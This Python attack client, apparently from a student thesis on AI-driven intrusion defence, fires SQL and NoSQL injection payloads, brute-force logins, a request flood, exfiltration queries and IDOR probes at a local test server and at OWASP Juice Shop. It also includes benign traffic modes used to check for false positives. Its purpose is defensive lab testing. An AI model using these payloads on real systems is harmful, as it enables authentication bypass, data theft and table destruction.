"""Cliente HTTP atacante. Faz requests reais contra o server.py.

Modos:
  sqli          — SQL injection contra Postgres /pg/login e /pg/search
  nosqli        — NoSQL injection contra Mongo /mongo/login e /mongo/find
  brute-force   — Tenta múltiplas senhas no /pg/login
  ddos          — Volume alto de requests concorrentes
  exfil         — Tenta dump completo via /pg/query
  privesc       — User comum tenta acessar tabela sensível
  full          — Roda todos sequencialmente (contra o server.py caseiro)
  juice-shop    — SQLi contra o OWASP Juice Shop, via proxy (alvo :9000)

Uso:
  python -m access_defense.attacker --mode sqli
  python -m access_defense.attacker --mode brute-force --rounds 50
  python -m access_defense.attacker --mode ddos --concurrency 20 --requests 200
  python -m access_defense.attacker --target http://localhost:8000 --mode full
  python -m access_defense.attacker --target http://localhost:9000 --mode juice-shop
"""

from __future__ import annotations

import argparse
import concurrent.futures
import json
import time
from dataclasses import dataclass, field
from typing import Any

import requests


DEFAULT_TARGET = "http://localhost:8000"


@dataclass
class AttackReport:
    mode: str
    requests_sent: int = 0
    successful_breaches: int = 0
    blocked_by_defense: int = 0
    errors: int = 0
    samples: list[dict[str, Any]] = field(default_factory=list)
    duration_s: float = 0.0


# ============================================================================
# PAYLOADS
# ============================================================================

SQLI_LOGIN_PAYLOADS = [
    {"username": "admin' --", "password": "qualquer"},
    {"username": "' OR '1'='1", "password": "' OR '1'='1"},
    {"username": "admin", "password": "' OR '1'='1' --"},
    {"username": "' UNION SELECT 1,'pwned','admin' --", "password": "x"},
]

SQLI_SEARCH_PAYLOADS = [
    "' UNION SELECT id, username, password, role, NULL FROM users --",
    "' OR 1=1 --",
    "'; DROP TABLE clientes; --",
    "' UNION SELECT NULL, table_name, NULL, NULL, NULL FROM information_schema.tables --",
]

EXFIL_QUERIES = [
    "SELECT username, password, role FROM users",
    "SELECT * FROM salarios",
    "SELECT table_name FROM information_schema.tables WHERE table_schema='public'",
]

NOSQLI_LOGIN_PAYLOADS = [
    {"username": {"$ne": None}, "password": {"$ne": None}},
    {"username": "admin", "password": {"$ne": "wrong"}},
    {"username": {"$gt": ""}, "password": {"$gt": ""}},
]

NOSQLI_FIND_PAYLOADS = [
    {"collection": "users", "filter": {"$where": "true"}},
    {"collection": "users", "filter": {"role": {"$ne": "nobody"}}},
    {"collection": "salarios", "filter": {"salario": {"$gt": 0}}},
]

BRUTE_FORCE_PASSWORDS = [
    "123456", "password", "admin", "admin123", "qwerty",
    "letmein", "welcome", "root", "toor", "12345",
    "iloveyou", "monkey", "dragon", "test", "guest",
    "analista", "analista123", "auditor", "auditor123",
]


# ============================================================================
# CORE
# ============================================================================


def _body(r) -> dict:
    # O server.py devolve 403 em JSON, mas o proxy.py devolve em texto puro
    # ("ip blocked: ..."). Lê os dois sem quebrar, pra o 403 contar como
    # bloqueio e nao como erro.
    try:
        return r.json()
    except Exception:
        return {"_raw": r.text[:500]}


def _post(target: str, path: str, payload: dict, timeout: float = 5.0) -> dict | None:
    try:
        r = requests.post(target + path, json=payload, timeout=timeout)
        if r.status_code == 403:
            return {"_blocked": True, "status": 403, "body": _body(r)}
        return {"status": r.status_code, "body": _body(r)}
    except Exception as exc:
        return {"_error": str(exc)}


def _get(target: str, path: str, params: dict, timeout: float = 5.0) -> dict | None:
    try:
        r = requests.get(target + path, params=params, timeout=timeout)
        if r.status_code == 403:
            return {"_blocked": True, "status": 403, "body": _body(r)}
        return {"status": r.status_code, "body": _body(r)}
    except Exception as exc:
        return {"_error": str(exc)}


def _tally(report: AttackReport, response: dict | None, success_pred):
    report.requests_sent += 1
    if response is None or "_error" in (response or {}):
        report.errors += 1
        return
    if response.get("_blocked"):
        report.blocked_by_defense += 1
        return
    body = response.get("body", {})
    if success_pred(body):
        report.successful_breaches += 1
        if len(report.samples) < 5:
            report.samples.append(_truncate(body))


def _truncate(body: dict) -> dict:
    out = dict(body)
    if "rows" in out and isinstance(out["rows"], list):
        out["rows"] = out["rows"][:3]
    return out


# ============================================================================
# MODOS
# ============================================================================


def attack_sqli(target: str) -> AttackReport:
    report = AttackReport(mode="sqli")
    started = time.perf_counter()

    for payload in SQLI_LOGIN_PAYLOADS:
        resp = _post(target, "/pg/login", payload)
        _tally(report, resp, lambda b: b.get("authenticated") is True or len(b.get("rows", [])) > 0)

    for payload in SQLI_SEARCH_PAYLOADS:
        resp = _get(target, "/pg/search", {"table": "clientes", "q": payload})
        _tally(report, resp, lambda b: len(b.get("rows", [])) > 5)

    report.duration_s = round(time.perf_counter() - started, 3)
    return report


def attack_nosqli(target: str) -> AttackReport:
    report = AttackReport(mode="nosqli")
    started = time.perf_counter()

    for payload in NOSQLI_LOGIN_PAYLOADS:
        resp = _post(target, "/mongo/login", payload)
        _tally(report, resp, lambda b: b.get("authenticated") is True)

    for payload in NOSQLI_FIND_PAYLOADS:
        resp = _post(target, "/mongo/find", payload)
        _tally(report, resp, lambda b: len(b.get("rows", [])) > 0)

    report.duration_s = round(time.perf_counter() - started, 3)
    return report


def attack_brute_force(target: str, rounds: int = 20, user: str = "admin") -> AttackReport:
    report = AttackReport(mode="brute-force")
    started = time.perf_counter()

    passwords = (BRUTE_FORCE_PASSWORDS * (rounds // len(BRUTE_FORCE_PASSWORDS) + 1))[:rounds]
    for pwd in passwords:
        resp = _post(target, "/pg/login", {"username": user, "password": pwd})
        _tally(report, resp, lambda b: b.get("authenticated") is True)

    report.duration_s = round(time.perf_counter() - started, 3)
    return report


def attack_ddos(target: str, total_requests: int = 200, concurrency: int = 20) -> AttackReport:
    report = AttackReport(mode="ddos")
    started = time.perf_counter()

    def hit(_i):
        return _get(target, "/pg/search", {"table": "clientes", "q": "a"})

    with concurrent.futures.ThreadPoolExecutor(max_workers=concurrency) as pool:
        for resp in pool.map(hit, range(total_requests)):
            _tally(report, resp, lambda b: len(b.get("rows", [])) >= 0)

    report.duration_s = round(time.perf_counter() - started, 3)
    return report


def attack_exfil(target: str) -> AttackReport:
    report = AttackReport(mode="exfil")
    started = time.perf_counter()

    for sql in EXFIL_QUERIES:
        resp = _post(target, "/pg/query", {"sql": sql})
        _tally(report, resp, lambda b: len(b.get("rows", [])) > 0)

    report.duration_s = round(time.perf_counter() - started, 3)
    return report


def attack_privesc(target: str) -> AttackReport:
    report = AttackReport(mode="privesc")
    started = time.perf_counter()

    # user comum tenta ler salarios
    resp = _get(target, "/pg/search", {"table": "salarios", "q": "", "user": "joao"})
    _tally(report, resp, lambda b: len(b.get("rows", [])) > 0)
    # depois com nome de coluna
    resp = _get(target, "/pg/search", {"table": "salarios", "q": "%", "user": "joao"})
    _tally(report, resp, lambda b: len(b.get("rows", [])) > 0)

    report.duration_s = round(time.perf_counter() - started, 3)
    return report


# ============================================================================
# TRÁFEGO LEGÍTIMO — controle de falsos positivos (battery.py --benign)
# ============================================================================
# Usuários e senhas válidos do seed (scripts/init_postgres.sql). Nenhum desses
# modos é ataque: a resposta correta do agente é não agir (no_action).

LEGIT_USERS = [("joao", "joao2024"), ("maria", "maria2024"), ("analista", "analista123")]
LEGIT_TERMS = ["Ana", "Bruno", "Carla", "Diego", "Erica"]
SPECIAL_TERMS = ["O'Connor", "D'Ávila", "50%"]


def _benign(mode: str, calls) -> AttackReport:
    """Executa requisições legítimas; breaches fica 0, pois não há invasão."""
    report = AttackReport(mode=mode)
    started = time.perf_counter()
    for call in calls:
        _tally(report, call(), lambda b: False)
    report.duration_s = round(time.perf_counter() - started, 3)
    return report


def benign_logins(target: str) -> AttackReport:
    """C1: 5 logins corretos."""
    creds = LEGIT_USERS + LEGIT_USERS[:2]
    return _benign("benign-logins", [
        lambda u=u, p=p: _post(target, "/pg/login", {"username": u, "password": p}) for u, p in creds])


def benign_typo(target: str) -> AttackReport:
    """C2: 2 senhas erradas e depois a correta (abaixo do limiar de 3 do brute_force)."""
    pwds = ["maria2023", "Maria2024", "maria2024"]
    return _benign("benign-typo", [
        lambda p=p: _post(target, "/pg/login", {"username": "maria", "password": p}) for p in pwds])


def benign_search(target: str) -> AttackReport:
    """C3: 5 buscas comuns em clientes."""
    return _benign("benign-search", [
        lambda q=q: _get(target, "/pg/search", {"table": "clientes", "q": q, "user": "analista"}) for q in LEGIT_TERMS])


def benign_special(target: str) -> AttackReport:
    """C4: buscas legítimas com apóstrofo e %."""
    return _benign("benign-special", [
        lambda q=q: _get(target, "/pg/search", {"table": "clientes", "q": q, "user": "analista"}) for q in SPECIAL_TERMS])


def benign_burst(target: str, total: int = 15, gap_s: float = 0.6) -> AttackReport:
    """C5: pico de uso abaixo do limiar de 20 do ddos (15 buscas em ~10 s)."""
    def hit(q):
        time.sleep(gap_s)
        return _get(target, "/pg/search", {"table": "clientes", "q": q, "user": "analista"})
    terms = (LEGIT_TERMS * 3)[:total]
    return _benign("benign-burst", [lambda q=q: hit(q) for q in terms])


def benign_admin(target: str) -> AttackReport:
    """C6: as mesmas requisições do privesc, feitas por admin (acesso legítimo)."""
    return _benign("benign-admin", [
        lambda q=q: _get(target, "/pg/search", {"table": "salarios", "q": q, "user": "admin"}) for q in ("", "%")])


# ============================================================================
# ALVO OWASP — JUICE SHOP (via proxy.py)
# ============================================================================

# Mapa de endpoints nativos do OWASP Juice Shop (estáveis, documentados pela
# OWASP). Todo request passa pelo proxy (:9000), que loga em access_logs e
# aplica o 403. Cada entrada: (metodo, path) — path com {id} e formatado na hora.
JUICESHOP_ENDPOINTS = {
    "login": ("POST", "/rest/user/login"),       # auth-bypass por SQLi (campo email)
    "search": ("GET", "/rest/products/search"),  # SQLi via querystring q
    "users": ("GET", "/api/Users"),              # listagem de usuarios (exfil/broken-access)
    "products": ("GET", "/api/Products"),        # listagem de produtos (enumeracao)
    "basket": ("GET", "/rest/basket/{id}"),      # IDOR — cesta de outro usuario (privesc)
}

JUICESHOP_LOGIN = JUICESHOP_ENDPOINTS["login"][1]
JUICESHOP_SEARCH = JUICESHOP_ENDPOINTS["search"][1]

# E-mails reais que o Juice Shop semeia. Alvos do brute-force no login nativo.
JUICESHOP_USERS = ["admin@juice-sh.op", "jim@juice-sh.op", "bender@juice-sh.op"]

# Payloads de login específicos do Juice Shop. Diferente do server.py (Postgres,
# tabela própria), o Juice Shop usa SQLite com schema próprio, então os bypass
# que funcionam são outros. Estes são os auth-bypass clássicos documentados pela
# OWASP (campo 'email'): fecham a string e comentam o resto da query, logando
# como o 1º usuário da tabela (o admin). Sucesso = devolve token de autenticação.
JUICESHOP_LOGIN_PAYLOADS = [
    {"email": "' OR true--", "password": "x"},
    {"email": "' OR 1=1--", "password": "x"},
    {"email": "admin@juice-sh.op'--", "password": "x"},
]


def attack_juiceshop(target: str) -> AttackReport:
    """SQLi contra o OWASP Juice Shop, pelos endpoints nativos. Aponte --target
    para o proxy, ex.: http://localhost:9000 (ou http://proxy:9000 dentro do
    Docker), pra entrar no ciclo de defesa (access_logs + 403).
    """
    report = AttackReport(mode="juice-shop")
    started = time.perf_counter()

    # 1) SQLi no login — auth-bypass pelo campo 'email'.
    #    Sucesso = Juice Shop devolveu token de autenticação (invasão real).
    for body in JUICESHOP_LOGIN_PAYLOADS:
        resp = _post(target, JUICESHOP_LOGIN, body)
        _tally(
            report, resp,
            lambda b: bool((b.get("authentication") or {}).get("token")),
        )

    # 2) SQLi na busca de produtos — injeção via querystring 'q'.
    #    Reusa os payloads de SQLi do server.py como tráfego de ataque: mesmo
    #    quando não extraem dados do schema do Juice Shop, são detectados e
    #    bloqueados pela IA (que é o ponto do ciclo de defesa).
    for payload in SQLI_SEARCH_PAYLOADS:
        resp = _get(target, JUICESHOP_SEARCH, {"q": payload})
        _tally(report, resp, lambda b: len(b.get("data", [])) > 0)

    # 3) Brute-force no login nativo — e-mails reais semeados pelo Juice Shop.
    #    Sucesso = token de autenticação devolvido.
    for email in JUICESHOP_USERS:
        for pwd in BRUTE_FORCE_PASSWORDS:
            resp = _post(target, JUICESHOP_LOGIN, {"email": email, "password": pwd})
            _tally(report, resp, lambda b: bool((b.get("authentication") or {}).get("token")))

    # 4) Exfiltração / broken-access — tenta listar todos os usuários e cestas
    #    de outro usuário (IDOR). Em produção exigiria admin; aqui o tráfego é
    #    detectado e bloqueado pela IA. Sucesso = devolveu dados.
    resp = _get(target, JUICESHOP_ENDPOINTS["users"][1], {})
    _tally(report, resp, lambda b: len(b.get("data", [])) > 0)
    for basket_id in (1, 2, 3):
        resp = _get(target, JUICESHOP_ENDPOINTS["basket"][1].format(id=basket_id), {})
        _tally(report, resp, lambda b: len(b.get("data", [])) > 0 if isinstance(b.get("data"), list) else bool(b.get("data")))

    report.duration_s = round(time.perf_counter() - started, 3)
    return report


# ============================================================================
# CLI
# ============================================================================


MODES = {
    "sqli": attack_sqli,
    "nosqli": attack_nosqli,
    "brute-force": lambda t: attack_brute_force(t),
    "ddos": lambda t: attack_ddos(t),
    "exfil": attack_exfil,
    "privesc": attack_privesc,
    "juice-shop": attack_juiceshop,
}


def main():
    parser = argparse.ArgumentParser(description="Atacante HTTP do TCC.")
    parser.add_argument("--target", default=DEFAULT_TARGET)
    parser.add_argument(
        "--mode",
        choices=list(MODES.keys()) + ["full"],
        default="full",
    )
    parser.add_argument("--rounds", type=int, default=20)
    parser.add_argument("--requests", type=int, default=200)
    parser.add_argument("--concurrency", type=int, default=20)
    args = parser.parse_args()

    if args.mode == "full":
        # 'full' ataca o server.py caseiro; juice-shop tem endpoints próprios
        # e alvo próprio (o proxy :9000), então fica de fora e é rodado à parte.
        reports = [fn(args.target) for name, fn in MODES.items() if name != "juice-shop"]
    elif args.mode == "brute-force":
        reports = [attack_brute_force(args.target, rounds=args.rounds)]
    elif args.mode == "ddos":
        reports = [attack_ddos(args.target, total_requests=args.requests, concurrency=args.concurrency)]
    else:
        reports = [MODES[args.mode](args.target)]

    print(json.dumps([r.__dict__ for r in reports], indent=2, default=str))


if __name__ == "__main__":
    main()
